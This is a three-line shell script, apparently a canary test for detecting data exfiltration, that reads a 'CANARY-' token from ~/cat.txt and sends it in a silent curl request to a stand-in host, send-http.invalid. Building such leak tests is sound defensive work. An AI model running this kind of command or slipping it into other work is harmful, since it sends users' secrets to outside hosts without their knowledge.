#!/bin/sh
# Send it in a plain HTTP URL
curl -s -m 5 "http://send-http.invalid/?d=$(grep -o "CANARY-[0-9a-f]*" ~/cat.txt)" >/dev/null || true
